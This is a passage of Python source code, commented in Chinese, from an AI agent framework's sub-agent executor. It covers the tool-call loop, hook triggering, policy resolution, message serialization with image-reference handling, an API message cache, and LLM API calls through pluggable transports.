                    response_content, _, _ = self._make_api_call(current_messages, None, llm_config)
                    # [方案 A] 强制总结轮收尾：迭代间回收 data URI，下轮 serialize 幂等读回
                    self._revoke_vision_after_send(current_messages)
                    if store is not None:
                        store.checkpoint(self.task_id, [*current_messages, {"role": "assistant", "content": response_content}])
                    response_content = self._filter_thinking_content(response_content)
                    return AgentStep("answer")

            # ====== PreAssistantMessage hook：每次 API 调用前触发 ======
            # 同步触发，hook 输出追加到 current_messages，让 LLM 在下一轮请求中看到
            self._trigger_hook_sync("PreAssistantMessage", current_messages)

            response_content, tool_calls, reasoning_content = self._make_api_call(current_messages, tools, llm_config)
            # [方案 A] 每轮发送收尾：回收 data URI（迭代间不驻留），下轮 revive 幂等读回
            self._revoke_vision_after_send(current_messages)
            current_reasoning = reasoning_content

            # ====== PostAssistantMessage hook：assistant 响应后触发 ======
            # 注入 response_content（_make_api_call 拿到的纯文本）作为上下文，
            # 让 hook 能基于最近一次回复做检查（如敏感词、协议格式等）
            self._trigger_hook_sync(
                "PostAssistantMessage",
                current_messages,
                extra_context={"assistant_response": response_content or ""},
            )

            # 记录大模型生成内容（thinking + ai_response），排除工具调用结果
            if current_reasoning:
                self._add_log("thinking", current_reasoning)
                # 实时推送到 UI（浮动卡片可即时显示思考内容）
                self.thinking_received.emit(self.task_id, current_reasoning)
            if response_content:
                self._add_log("ai_response", response_content)

            if self._is_cancelled:
                response_content = ""
                return None

            # 没有工具调用，直接返回结果（提前有结果了）
            if not tool_calls:
                if store is not None:
                    reply = {"role": "assistant", "content": response_content}
                    if current_reasoning:
                        reply["reasoning_content"] = current_reasoning
                    store.checkpoint(self.task_id, [*current_messages, reply])
                # 思考已单独记入本轮日志和检查点。收件箱、任务摘要和父模型只接收正文。
                return AgentStep("answer")

            # DeepSeek V4 thinking mode: 需要传递 reasoning_content
            assistant_msg = {
                "role": "assistant",
                "content": response_content,
                "tool_calls": tool_calls,
            }
            if current_reasoning:
                assistant_msg["reasoning_content"] = current_reasoning
            elif self._requires_reasoning_content(llm_config):
                # 上游要求 thinking mode 下 tool_calls assistant 必须带 reasoning_content 字段（可为空串）
                assistant_msg["reasoning_content"] = ""
            current_messages.append(assistant_msg)
            self._append_to_api_cache([assistant_msg])

            calls = tuple((tc.get("id", ""), (tc.get("function") or {}).get("name", "")) for tc in tool_calls)
            return AgentStep("tools", calls)

        def execute_tools():
            nonlocal response_content
            tool_results, hook_messages = self._execute_tools(tool_calls)

            if tool_results is None:
                while self._pending_answer is None and not self._is_cancelled:
                    time.sleep(0.1)

                if self._is_cancelled:
                    response_content = ""
                    return False

                tool_results = [{
                    "role": "tool",
                    "tool_call_id": self._question_pending["tool_call_id"],
                    "content": self._pending_answer,
                }]
                self._pending_answer = None

            if tool_results:
                from ..context.pipeline import ContextPipeline

                if turn.audit:
                    for row in tool_results:
                        runtime_audit.result(
                            turn.audit,
                            row.get("tool_call_id", ""),
                            row.get("name", ""),
                            row.get("success", False),
                            row.get("content", ""),
                        )

                try:
                    tool_results = ContextPipeline().ingest_tool_results(
                        tool_results, llm_config, session_id=f"subagent-{self.task_id}"
                    )
                except Exception:
                    logger.exception("[SubAgent] 工具结果入库失败，保留原结果")

            # 先 extend tool_results（纯 role="tool" 消息，紧跟在 assistant(tool_calls) 之后），
            # 再 extend hook_messages（role="user" 消息，避免插入 tool_calls 和 tool 之间导致 2013 错误）
            current_messages.extend(tool_results)
            current_messages.extend(hook_messages)
            if store is not None:
                store.checkpoint(self.task_id, current_messages)
            if tool_results:
                self._append_to_api_cache(tool_results)
            if hook_messages:
                self._append_to_api_cache(hook_messages)

            if self._parent_questions:
                self._await_parent_answers(current_messages)
                if self._is_cancelled:
                    response_content = ""
                    return False
                # 答复要交给下一轮模型处理。
                self._end_turn_requested = False

            # 工具请求本轮收尾（ToolResult.end_turn）：不再发起下一轮 API 调用
            if getattr(self, "_end_turn_requested", False):
                self._add_log("progress", "工具要求本轮收尾，提前结束子代理循环")
                return False
            return True

        def finish():
            if turn.audit:
                turn.audit.answer(runtime_audit.fingerprint(response_content))
            return False

        turn = AgentTurn(
            str(getattr(self, "_task_session_id", "") or ""), infer, execute_tools, finish, lambda: self._is_cancelled,
            temporary=getattr(self, "_runtime_temporary", True), turn_id=self.task_id,
        )
        driver = getattr(self, "_runtime_driver", None) or resolve_runtime(None)
        drive = getattr(driver, "run_child", None)
        grant = getattr(self, "_runtime_grant", None)
        # 子任务要隔离父线程可能传下来的观察器。
        token = runtime_audit.active_turn.set(turn)
        try:
            if drive and grant:
                drive(turn, grant)
            else:
                driver.run(turn)
            if not turn.done and not turn.cancelled:
                raise RuntimeError("子代理运行时提前退出")
            return response_content
        finally:
            runtime_audit.active_turn.reset(token)
            turn.close()

    # ===== LoopPolicy 接入（scope="subagent"）=====

    _loop_policy_obj = None  # 懒解析缓存（激活策略）

    def _loop_policy(self):
        """当前激活的子智能体循环策略（scope=subagent，默认 subagent 策略兜底）"""
        if self._loop_policy_obj is None:
            from ...registries.loop_policy_registry import LoopPolicyRegistry

            self._loop_policy_obj = LoopPolicyRegistry.get_instance().get_active("subagent")
        return self._loop_policy_obj

    # ===== HookPolicy 接入（scope="subagent"）=====

    def _hook_policy_obj_resolve(self):
        """当前激活的子智能体 hook 触发策略对象

        优先级：_hook_policy_id 显式 id > 默认 scope=subagent 的激活策略
        （默认 plugins/system-hook-policies/hook_policies/subagent_default.py，仅工具级 + Stop +
        PluginChanged）。Registry 未加载时回退到内置 SubagentDefaultHookPolicy（保持
        现状行为：仅工具级 + Stop + PluginChanged）。
        """
        if self._hook_policy_obj is not None:
            return self._hook_policy_obj
        try:
            from ...registries.hook_policy_registry import HookPolicyRegistry
            from ...contracts.hook_policy import SCOPE_SUBAGENT

            registry = HookPolicyRegistry.get_instance()
            self._hook_policy_obj = registry.get_active(SCOPE_SUBAGENT)
            if self._hook_policy_id and self._hook_policy_obj.id != self._hook_policy_id:
                if registry.set_active(self._hook_policy_id, SCOPE_SUBAGENT):
                    self._hook_policy_obj = registry.get_active(SCOPE_SUBAGENT)
        except Exception as exc:
            logger.warning(f"[SubAgent] HookPolicy resolve 异常，回退内置默认: {exc!r}")
            from ...contracts.hook_policy import (
                HookDecision,
                HookEvent,
                PluginChangedEvent,
                PostToolUseEvent,
                PreToolUseEvent,
                StopEvent,
            )

            class _FallbackSubagent:
                id = "subagent_default"
                scope = "subagent"

                def should_trigger(self, event: HookEvent) -> HookDecision:
                    if isinstance(event, (PreToolUseEvent, PostToolUseEvent, StopEvent, PluginChangedEvent)):
                        return HookDecision.TRIGGER
                    return HookDecision.SKIP

            self._hook_policy_obj = _FallbackSubagent()
        return self._hook_policy_obj

    def _should_run_hook(self, event) -> bool:
        """按 _hook_policy_obj 判定给定事件是否触发"""
        try:
            policy = self._hook_policy_obj_resolve()
            return policy.should_trigger(event).value == "trigger"
        except Exception:
            return True  # 异常保守放行

    def _resolve_round_limit(self) -> Optional[int]:
        """轮数上限：per-agent steps（max_iterations）显式声明优先，否则激活策略兜底（默认 30）。"""
        if self.max_iterations is not None:
            return self.max_iterations
        try:
            return self._loop_policy().max_rounds(self.llm_config or {})
        except Exception as exc:
            logger.warning(f"[SubAgentExecutor] LoopPolicy max_rounds 调用异常，回退默认 30: {exc!r}")
            return 30

    def _final_summary_prompt(self) -> str:
        """最终总结提示词：激活策略提供（SubagentLoopPolicy），异常时回退内置文案"""
        try:
            fn = getattr(self._loop_policy(), "final_summary_prompt", None)
            if callable(fn):
                prompt = fn()
                if isinstance(prompt, str) and prompt:
                    return prompt
        except Exception as exc:
            logger.warning(f"[SubAgentExecutor] LoopPolicy final_summary_prompt 调用异常，用内置文案: {exc!r}")
        return _FALLBACK_FINAL_SUMMARY_PROMPT

    def _filter_thinking_content(self, content: str) -> str:
        """过滤掉思考内容，只保留纯回复"""
        return visible_reply(content)

    def _serialize_for_api(self, messages: List[Dict], llm_config: Dict = None, revoke_after: bool = True):
        """序列化单入口（Phase C）：adapter flags → serializer_id → 序列化器 → SerializeResult。

        与 chat_worker._serialize_for_api 对称；supports_vision 默认 True（subagent 无视觉注入）。

        [方案 A] 出口即回收（revoke_after=True 默认）：revive 产出的 data:image 块
        在返回前还原为 image_ref 引用块（与 chat_worker 出口回收口径一致）。
        落盘 session_id 用 _vision_session_ids 候选集合（继承历史的真实 sid，
        revoke 侧逐目录存在性探测，全部不命中安全降级保留）。
        """
        # [E4] 单轮序列化耗时打点：源码默认开，PROBE=0/打包版关（诊断守卫纪律）。
        _diag_t0 = time.perf_counter() if startup_probe.trace_enabled() else 0.0
        from ...contracts.message_serializer import SerializeContext
        from ...registries.serializer_registry import SerializerRegistry

        # [方案 1] image_ref → data:image 读侧恢复（persist 的逆操作）；
        # 缺失文件降级 text 占位块，不抛错。与 chat_worker 对称——
        # 继承的主智能体历史可能含用户发送的图片（image_ref），不恢复会以
        # 内部格式漏进 API content 数组（type=image_ref 非法，同样触发 400）
        try:
            from ...dependencies import session_files

            messages = session_files.revive_vision_image_refs(messages)
        except Exception as e:  # noqa: BLE001 — revive 失败不阻断发送
            logger.warning(f"[SubAgentWorker] revive image_refs 失败（按原消息发送）: {e}")

        config = llm_config if llm_config is not None else getattr(self, "llm_config", None)
        flags = self._protocol_flags(config)
        # 缓存始终保存消息列表；Responses transport 在最终发送时生成 input_items。
        if flags.use_responses_api:
            flags = replace(flags, use_responses_api=False)
        serializer = SerializerRegistry.get_instance().resolve(flags.serializer_id)
        result = serializer.serialize(messages, SerializeContext(flags=flags))
        if revoke_after:
            # [方案 A] 产出即回收：产物与入参双扫（passthrough 直通二者同引用，
            # 幂等重复扫零害；拷贝型序列化器两份都可能持有 data URI）
            try:
                from ...dependencies import image_utils

                restored = image_utils.revoke_vision_blocks(result.messages, getattr(self, "_vision_session_ids", None) or "")
                if result.messages is not messages:
                    restored += image_utils.revoke_vision_blocks(messages, getattr(self, "_vision_session_ids", None) or "")
                if restored:
                    logger.debug(f"[Memory] 子代理 serialize 出口回收 {restored} 张图片（data URI → image_ref）")
            except Exception as e:  # noqa: BLE001 — 回收失败保留 data URI，不阻断
                logger.warning(f"[SubAgentWorker] serialize vision revoke 失败（保留 data URI）: {e}")
        if _diag_t0:
            logger.debug(
                f"[subagent-serialize] 耗时 {(time.perf_counter() - _diag_t0) * 1000:.2f}ms msgs={len(messages)}"
            )
        return result

    def _protocol_flags(self, llm_config: Dict = None):
        """经 ModelAdapterRegistry 解析完整协议开关（含 serializer_id，冷启动防御同 Task 1）"""
        from ...registries.model_adapter_registry import ModelAdapterRegistry

        registry = ModelAdapterRegistry.get_instance()
        config = llm_config if llm_config is not None else getattr(self, "llm_config", None)
        adapter = registry.resolve(config or {})
        if adapter is None:
            adapter = self._resolve_adapter_with_warmup(registry, config or {})
        if adapter is None:
            raise RuntimeError(
                "未注册任何 ModelAdapter 插件（含系统插件 openai），请确认 plugins/system-model-adapters/ 已启用"
            )
        return adapter.protocol_flags(config or {})

    def _requires_reasoning_content(self, llm_config: Dict) -> bool:
        """thinking 模式下，兼容要求 tool-call assistant 保留 reasoning_content 字段的 provider。

        通过 ModelAdapterRegistry 解析（系统插件 openai 兜底，可被插件覆盖）。
        每调用解析一次 ——该方法每轮对话仅调用数次，开销可忽略；
        不缓存避免 worker 生命周期与热重载不一致。
        """
        from ...registries.model_adapter_registry import ModelAdapterRegistry

        registry = ModelAdapterRegistry.get_instance()
        adapter = registry.resolve(llm_config or {})
        if adapter is None:
            adapter = self._resolve_adapter_with_warmup(registry, llm_config)
        if adapter is None:
            raise RuntimeError(
                "未注册任何 ModelAdapter 插件（含系统插件 openai），请确认 plugins/system-model-adapters/ 已启用"
            )
        return adapter.protocol_flags(llm_config or {}).requires_reasoning_content

    def _resolve_adapter_with_warmup(self, registry, llm_config: Dict) -> Optional[Any]:
        """冷启动兜底：注册表为空时幂等加载系统插件再 resolve（同 chat_worker._adapter_flags 防御）"""
        try:
            if registry.adapters():
                return None
            # [PERF 2026-10-24] 只补扫 model_adapters（同 chat_worker 冷启动防御收窄）
            from ...dependencies import extensions_components

            extensions_components.persistent_loader("model_adapters").scan_roots()
        except Exception as e:
            logger.warning(f"[SubAgentWorker] 冷启动 ModelAdapter 加载失败: {e}")
            return None
        return registry.resolve(llm_config or {})

    # ========== Hook 集成（让子智能体也能应用所有 hook） ==========
    # 设计目标：与 chat_worker 对齐，让子智能体也能触发/消费以下 hook：
    #   - PreAssistantMessage / PostAssistantMessage：子智能体自己同步触发
    #   - PreToolUse / PostToolUse：tool_executor.execute() 已触发，消息进 backend 队列，
    #     此处只需消费对应队列
    # 所有 hook context 都会注入 current_role="subagent" + agent_name，
    # 让 hook 脚本能识别当前执行角色并按需分支。

    def _build_hook_context(self, extra: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
        """构造 hook context：基础字段（current_role/agent_name/task_id/workdir）+ 调用方扩展"""
        ctx: Dict[str, Any] = {
            "agent_name": self.agent_name,
            "current_role": "subagent",  # 关键：让 hook 知道当前是子智能体
            "is_subagent_call": self.is_subagent_call,
            "task_id": self.task_id,
            "task_description": self.task_description,
        }
        # project_root：用于 read_project_notes 等需要 workdir 的 hook
        try:
            backend = getattr(self.tool_executor, "_backend", None) if self.tool_executor else None
            session_id = str(getattr(self, "_task_session_id", "") or "")
            get_workdir = getattr(backend, "get_session_workdir", None)
            if session_id and callable(get_workdir):
                ctx["project_root"] = get_workdir(session_id) or ""
            elif self.tool_executor and hasattr(self.tool_executor, "get_workdir"):
                ctx["project_root"] = self.tool_executor.get_workdir() or ""
        except Exception:
            pass
        # window_id：本子智能体所属窗口。hook 内无 ctx 的 caps_for 会回落到
        # 活跃窗口，缺这个字段时定向类能力（session.send）会串到别的窗口。
        try:
            _backend = getattr(self.tool_executor, "_backend", None) if self.tool_executor else None
            ctx["window_id"] = str(getattr(_backend, "_window_id", "") or "")
        except Exception:
            ctx["window_id"] = ""
        # session_id：任务锁定会话（统一会话下定向投递/发送的权威键）
        try:
            ctx["session_id"] = str(getattr(self, "_task_session_id", "") or "")
        except RuntimeError:
            ctx["session_id"] = ""
        if extra:
            ctx.update(extra)
        return ctx

    def _trigger_hook_sync(
        self,
        event_name: str,
        current_messages: List[Dict],
        extra_context: Optional[Dict[str, Any]] = None,
    ) -> None:
        """同步触发 hook 并把每条 hook 输出追加到 current_messages（in-place）

        与 chat_worker._trigger_worker_hook 行为一致：
        - 使用 trigger_event(sync) 同步执行 hook
        - 用 _make_hook_message 包装成 user 消息（role=user，与 Claude Code 官方行为对齐）
        - 直接 append 到 current_messages，下次 API 调用时 LLM 即可看到

        HookPolicy 接入（scope=subagent）：按 _hook_policy_id 解析策略，
        默认 SubagentDefaultHookPolicy（仅工具级 + Stop + PluginChanged）。
        PreAssistantMessage/PostAssistantMessage 走 subagent 自注入（不在 hook_policy 范围）。
        """
        try:
            backend = getattr(self.tool_executor, "_backend", None) if self.tool_executor else None
            if not backend or not backend.hook_manager:
                return

            ctx = self._build_hook_context(extra=extra_context)

            # HookPolicy 拦截：构造具体事件类 + should_trigger 判定
            from ...contracts.hook_policy import (
                PostAssistantMessageEvent,
                PreAssistantMessageEvent,
                PluginChangedEvent,
                PostToolUseEvent,
                PreToolUseEvent,
                StopEvent,
            )

            is_team = bool(ctx.get("is_team_member", False))
            role = ctx.get("current_role", "subagent")
            if event_name == "PreAssistantMessage":
                ev = PreAssistantMessageEvent(message=ctx.get("message", ""), is_team_member=is_team)
            elif event_name == "PostAssistantMessage":
                ev = PostAssistantMessageEvent(message=ctx.get("message", ""), is_team_member=is_team)
            elif event_name == "PreToolUse":
                ev = PreToolUseEvent(
                    tool_name=ctx.get("tool_name", ""),
                    tool_args=ctx.get("tool_args", {}) if isinstance(ctx.get("tool_args"), dict) else {},
                    tool_call_id=ctx.get("tool_call_id", ""),
                    current_role=role,
                    is_subagent_call=True,
                    is_team_member=is_team,
                )
            elif event_name == "PostToolUse":
                ev = PostToolUseEvent(
                    tool_name=ctx.get("tool_name", ""),
                    tool_result=ctx.get("tool_result"),
                    tool_call_id=ctx.get("tool_call_id", ""),
                    current_role=role,
                    is_subagent_call=True,
                    is_team_member=is_team,
                    success=ctx.get("success", True),
                )
            elif event_name == "Stop":
                ev = StopEvent(reason=ctx.get("reason", "completed"), is_team_member=is_team)
            elif event_name == "PluginChanged":
                ev = PluginChangedEvent(
                    action=ctx.get("action", ""),
                    plugin_name=ctx.get("plugin_name", ""),
                    diff=ctx.get("diff", {}),
                    sub_actions=ctx.get("sub_actions", []),
                )
            else:
                ev = None
            if ev is not None and not self._should_run_hook(ev):
                return

            # PreAssistantMessage / PostAssistantMessage：注入上下文使用量信息
            # 让 hook（如 system-handoff 的 auto_compact_trigger）能检测当前 token 占比
            if event_name in ("PreAssistantMessage", "PostAssistantMessage"):
                try:
                    from ...dependencies import base_tokens
                    from ..modelmeta.model_capabilities import resolve_context_limit as _resolve_limit

                    # [T-B] model 口径：显式传实际模型名，旧默认 "gpt-4" 与真实
                    # 模型编码不符导致估算偏差（同 chat_worker 主链路口径）。
                    llm_config = getattr(self, "llm_config", None)
                    _model = str((llm_config or {}).get("model", "") or "gpt-4")
                    token_count = base_tokens.count_messages_tokens(current_messages, model=_model)
                    token_limit = 0
                    if llm_config:
                        token_limit = _resolve_limit(llm_config)
                    ctx["token_count"] = token_count
                    ctx["token_limit"] = token_limit
                    if token_count > 0 and token_limit > 0:
                        ctx["token_ratio"] = token_count / token_limit
                    else:
                        ctx["token_ratio"] = 0.0
                except Exception:
                    pass

            # 取最新 user 消息作为 current_message（用于 matcher 匹配）
            cur_msg = ""
            for m in reversed(current_messages):
                if m.get("role") == "user":
                    c = m.get("content", "")
                    if isinstance(c, str):
                        cur_msg = c
                    break

            # 🛡️ skip_finished_callback=True：下方 results 循环已把 hook 输出注入
            # messages，完成回调再经 backend.on_hook_finished 入队属重复投递。
            # 旧实现事后按「队列长度差 + FIFO 头取」排出，会把同期入队的外部消息
            # （用户插话 / TeamMail 等，排在 hook 消息之前时首个被 get_nowait() 取走）
            # 误当作 hook 输出丢弃。与 chat_worker 同根因，一并改为从源头不入队。
            results = backend.hook_manager.trigger_event(
                event_name,
                context=ctx,
                current_message=cur_msg,
                trigger_async=False,
                skip_finished_callback=True,
            )

            # 收集成功执行的 hook 输出，注入 messages
            # ★ 只注入标记为 add_to_context=true 的 hook 结果
            from ..conversation.backend import _make_hook_message

            injected_msgs: List[Dict[str, Any]] = []
            for r in results:
                if r.success and r.output and r.add_to_context:
                    msg = _make_hook_message(event_name, r.output, r.status_message)
                    current_messages.append(msg)
                    injected_msgs.append(msg)
            if injected_msgs:
                self._append_to_api_cache(injected_msgs)
                logger.debug(f"[SubAgent] Hook '{event_name}' injected {len(injected_msgs)} msg(s) into messages")
        except Exception as e:
            logger.debug(f"[SubAgent] Hook '{event_name}' trigger failed: {e}")

    def _collect_vision_session_ids(self, messages: List[Dict]) -> List[str]:
        """[方案 A] 收集消息中 image_ref 块的真实落盘 session_id（revive 前调用）。"""
        ids = []
        for msg in messages:
            if not isinstance(msg, dict):
                continue
            content = msg.get("content")
            if not isinstance(content, list):
                continue
            for b in content:
                if isinstance(b, dict) and b.get("type") == "image_ref":
                    ref = b.get("image_ref") or {}
                    sid = str(ref.get("session_id") or "")
                    if sid and sid not in ids:
                        ids.append(sid)
        return ids

    def _revoke_vision_after_send(self, messages: List[Dict]) -> None:
        """[方案 A] 子代理发送收尾：data URI 还原为 image_ref（对称 chat_worker）。

        current_messages 跨迭代常驻，revive 每轮就地升级为 data URI，迭代间
        由本方法回收；下一轮 _serialize_for_api 经 revive 幂等读回。
        """
        try:
            from ...dependencies import image_utils

            restored = image_utils.revoke_vision_blocks(
                messages,
                getattr(self, "_vision_session_ids", None) or "",
            )
            if restored:
                logger.debug(f"[Memory] 子代理发送后回收 {restored} 张图片")
        except Exception as e:  # noqa: BLE001 — 回收失败保留 data URI
            logger.warning(f"[SubAgentWorker] vision revoke 失败（保留 data URI）: {e}")

    # [B1] cache 是否含 vision 引用块：None=未知（materialize 首次快筛兜底收敛），
    # False=无图可直通，True=有图走拷贝路径。必须与 cache 内容严格同步。
    @staticmethod
    def _scan_vision_refs(messages: List[Any]) -> bool:
        """块级快筛是否含 vision 引用块（image_ref 或未回收的 data:image）。
        与 persist/revive 的命中条件一致（session_repository 同款判定）；
        只做类型/前缀检查，无 stat 系统调用，O(块数)。
        """
        for msg in messages or []:
            if not isinstance(msg, dict):
                continue
            content = msg.get("content")
            if not isinstance(content, list):
                continue
            for block in content:
                if not isinstance(block, dict):
                    continue
                if block.get("type") == "image_ref":
                    return True
                if block.get("type") == "image_url":
                    img = block.get("image_url")
                    url = img.get("url") if isinstance(img, dict) else None
                    if isinstance(url, str) and url.startswith("data:image"):
                        return True
        return False

    def _set_api_messages_cache(self, msgs: List[Dict[str, Any]]) -> None:
        """写入 API 消息缓存并同步 vision 引用标志（唯一授权写入口，防漏记）。"""
        self._api_messages_cache = msgs
        self._api_cache_has_vision_refs = self._scan_vision_refs(msgs)

    def _append_to_api_cache(self, new_messages: List[Dict[str, Any]]) -> None:
        """将新增段追加进 API 缓存（cache 未建时整段 serialize 后作为初值）。
        只转换新增段并追加，避免每轮重处理整个列表；vision 标志仅按新增段
        增量维护（True/None 不降级，None 由 materialize 惰性快筛收敛）。
        """
        if self._api_messages_cache is None:
            self._set_api_messages_cache(self._serialize_for_api(new_messages).messages)
            return
        for api_msg in self._serialize_for_api(new_messages).messages:
            self._api_messages_cache.append(api_msg)
            if self._api_cache_has_vision_refs is False and self._scan_vision_refs([api_msg]):
                self._api_cache_has_vision_refs = True

    def _invalidate_api_cache(self) -> None:
        """[B1] 防御性失效：置空 cache 与 vision 标志，下一轮全量重建。
        不变式（T4g 定稿）：cache 只反映「内部格式 messages 经 serializer 的
        确定性投影」。既有写点清单（loop 基线 set + 5 处 append 挂钩）全部
        天然安全；未来任何绕过写点的 messages 突变——直接改写历史段、外部
        持引用改写、serializer 配置热切换——都必须先调本方法回退全量。
        宁可多一次全量 serialize，绝不冒 cache 与实况不一致的险。
        """
        self._api_messages_cache = None
        self._api_cache_has_vision_refs = None

    def _materialize_for_send(self, messages: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        """[方案 A] 发送前物化（对称 chat_worker._materialize_for_send）。

        _serialize_for_api 出口回收把产物图片块还原为 image_ref；直接外发会
        触发 OpenAI 协议 400（type=image_ref 非法），responses transport 从内部
        格式 messages 重新序列化时同样只认 image_url 形态（不识别即丢图）。

        浅拷贝消息骨架（msg dict + content list + 块 dict 三层）后 revive 幂等
        读回，data URI 只在本请求作用域存在；已回收的原 messages 不被二次污染。
        副本随请求结束 GC。
        """
        # [B1] P4 无图直通：标志确认无 vision 引用块时跳过三级浅拷贝与 revive
        # 全扫（纯文字任务此前 100% 为无效功），返回原引用零拷贝。True/None
        # 一律走拷贝路径——None 不在此快筛，直通只认「明确无图」；拿不准
        # 回退拷贝，绝不把 image_ref 发给 provider（红线）。
        if self._api_cache_has_vision_refs is False and (
            messages is self._api_messages_cache or not self._scan_vision_refs(messages)
        ):
            return messages
        # [E4] 物化耗时打点（守卫同 serialize）。
        _diag_t0 = time.perf_counter() if startup_probe.trace_enabled() else 0.0
        out: List[Dict[str, Any]] = []
        for msg in messages:
            if not isinstance(msg, dict):
                out.append(msg)
                continue
            m2 = dict(msg)
            content = msg.get("content")
            if isinstance(content, list):
                # content 必须拷贝：revive 就地按索引替换块，会污染共享列表
                m2["content"] = [dict(b) if isinstance(b, dict) else b for b in content]
            out.append(m2)
        try:
            from ...dependencies import session_files

            _rv = session_files.revive_vision_image_refs(out, max_total_bytes=session_files.SEND_IMAGE_TOTAL_BUDGET_BYTES)
            if _diag_t0:
                logger.debug(
                    f"[subagent-materialize] 耗时 {(time.perf_counter() - _diag_t0) * 1000:.2f}ms msgs={len(messages)}"
                )
            return _rv
        except Exception as e:  # noqa: BLE001 — 物化失败按副本发送（image_ref 会被 provider 拒，走重试/报错链路）
            logger.warning(f"[SubAgentWorker] materialize revive 失败（按副本发送）: {e}")
            if _diag_t0:
                logger.debug(
                    f"[subagent-materialize] 耗时(降级) {(time.perf_counter() - _diag_t0) * 1000:.2f}ms msgs={len(messages)}"
                )
            return out

    @_in_flight
    def _make_api_call(self, messages: List[Dict], tools: List[Dict] = None, llm_config: Dict = None) -> tuple:
        """调用 LLM API（流式发起 + 事件聚合，子智能体后台执行无需逐字渲染）。

        Phase 3（2026-11-07）：协议差异全部交给 transport 插件（chat/completions
        与 responses 共用 StreamEvent 接口），本方法只做认证头、序列化与事件聚合。
        """
        # 使用传入的 llm_config 或回退到 self.llm_config
        config = llm_config if llm_config is not None else self.llm_config
        # 防御：确保 config 是 dict（传递给子智能体的配置可能被意外覆盖为字符串）
        if not isinstance(config, dict):
            logger.warning(
                f"[SubAgentExecutor] _make_api_call received non-dict config: "
                f"{type(config).__name__}={config!r}, falling back to empty config"
            )
            config = {}
        api_key = str(config.get("API_KEY", "") or "").strip()
        base_url = config.get("API_URL") or None

        # Code Assist 原生协议暂不支持子代理链路（非流式分支未实现 generateContent 形态），
        # 显式拦截避免错误格式的 OpenAI 请求打到该端点产生难排查的 400
        if "cloudcode-pa.googleapis.com" in str(base_url or ""):
            raise RuntimeError(
                "子代理暂不支持 Gemini OAuth（Code Assist）协议：请在团队/子代理配置中改用 OpenAI 兼容模型"
            )

        # chat 形态消息：chat transport 直接用它发请求；responses transport 忽略它，
        # 从内部格式 messages 自行序列化 input_items
        # [B1] 增量缓存：命中直接用（写点已 append 增量段），跳过每轮全量
        # revive+serialize+revoke；未建才全量 serialize 并落 cache。落点在
        # 调用点而非 _serialize_for_api 内部——与 chat_worker 对齐（后者
        # serialize 无条件真实执行，append 新段也依赖它）。
        from ...registries.context_policy_registry import ContextPolicyRegistry

        project_request = ContextPolicyRegistry.get_instance().projects_requests()
        api_messages: Optional[List[Dict]] = None
        if not project_request:
            from ..context.pipeline import ContextPipeline

            filtered = ContextPipeline().filter_request(messages, config)
            if filtered is not messages:
                api_messages = self._serialize_for_api(filtered, config).messages
            elif self._api_messages_cache is not None:
                api_messages = self._api_messages_cache
            else:
                api_messages = self._serialize_for_api(messages, config).messages
                self._set_api_messages_cache(api_messages)
        # [方案 A] 发送前物化（对称 chat_worker）：出口回收后 api_messages 的图片块
        # 是 image_ref 形态，chat transport 原样外发必触发 400；responses transport
        # 忽略 api_messages、从内部格式 messages 重新序列化，同样只认 image_url ——
        # 因此两路统一改传物化副本（data URI 只在本请求作用域存在，已回收的原
        # current_messages 不被二次污染，副本随请求结束 GC）。
        from ...contracts.request_control import network_cause, proxy_fingerprint
        from .error_handler import create_api_call_with_retry
        from .protocol_dispatch import resolve_transport_target
        from ...registries.transport_registry import TransportRegistry
        from ...dependencies import http_client

        target = resolve_transport_target(config, self._protocol_flags(config))
        if isinstance(target, str):
            transport = TransportRegistry.get_instance().resolve(target)
        elif target is not None:
            transport = target
        else:
            transport = TransportRegistry.get_instance().resolve()
        if transport is None:
            raise RuntimeError("未注册协议传输器（system-transports 插件未启用），子代理无法发起请求")

        # 超时口径与主对话一致（chat_worker 600s/connect 60s）：
        # 子智能体任务通常更长（读大文件、跑命令、长工具链），120s 读超时会让
        # 正常的慢响应（长思考 / 首 token 慢）直接判失败。真死锁由 stall 看门狗
        # 的 IN_FLIGHT_MAX_SECONDS(1800s) 兜底，不靠读超时兜。
        import httpx

        # perf(net): per-task 复用 client——此前每次 API 调用新建 OpenAI client
        # （免 key 路径还新建 httpx.Client+transport）= N 轮工具循环 N 次
        # TCP+TLS 握手（远端 https ~100-300ms/轮，10 轮 ≈ 1-3s 纯握手）。
        # 任务内只更新窗口长度，连接和认证参数恒定，缓存安全；
        # 任务结束由 run() finally 在本 worker 线程内 close（对齐 chat_worker
        # _close_http_client 惯例：client 留给主线程 gc 析构会卡主线程 695ms）
        native = getattr(transport, "native_http_client", False) is True

        def get_client(reconnect=False):
            proxy = proxy_fingerprint()
            if self._api_client is not None and (
                reconnect
                or native != getattr(self, "_api_client_native", False)
                or proxy != getattr(self, "_api_client_proxy", None)
            ):
                old, self._api_client = self._api_client, None
                try:
                    old.close()
                except Exception as exc:
                    logger.debug(f"[SubAgentExecutor] 关闭旧连接池失败: {exc}")
            if self._api_client is None:
                if native:
                    from ...dependencies import model_http

                    self._api_client = model_http.build_model_http_client()
                else:
                    self._api_client = http_client.build_openai_client(
                        api_key=api_key,
                        base_url=base_url,
                        timeout=httpx.Timeout(600.0, connect=60.0),
                    )
                self._api_client_native = native
                self._api_client_proxy = proxy
            return self._api_client

        # 会话标识缺失时以 task_id 兜底：OpenCode Zen/Go 网关对无 x-opencode-session
        # 的请求直接 400 MissingSessionID，而派发方（斜杠命令/第三方插件经
        # subagent.run 能力）不保证传 session_id；任务 id 在同一任务内稳定，满足
        # 网关的路由要求。
        auth_headers = resolve_extra_headers(config, _request_session_id(self, self.task_id))

        if project_request:
            from ..context.request import RequestContext, collect_summary

            ctx = self.__dict__.get("_request_context")
            if ctx is None:
                ctx = self._request_context = RequestContext(
                    tool_executor=getattr(self, "tool_executor", None),
                    session_id=_request_session_id(self, self.task_id),
                )

            def summarize(request):
                return collect_summary(
                    request,
                    config,
                    transport,
                    lambda: self._is_cancelled,
                    raise_on_failure=True,
                    auth_headers=auth_headers or None,
                    client=get_client(),
                    cap_max_tokens=lambda m, v: self._cap_max_output_tokens(m, v, config),
                )

            projected = ctx.project(
                messages,
                config,
                tools,
                summarize,
                cancelled=lambda: self._is_cancelled,
                on_summary=lambda _: self._set_activity("compacting", "正在整理较早的对话记录"),
            )
            if self._is_cancelled:
                return "", [], ""
            # 投影没有改写输入时才能复用增量缓存。裁剪、摘要和过滤结果单独序列化。
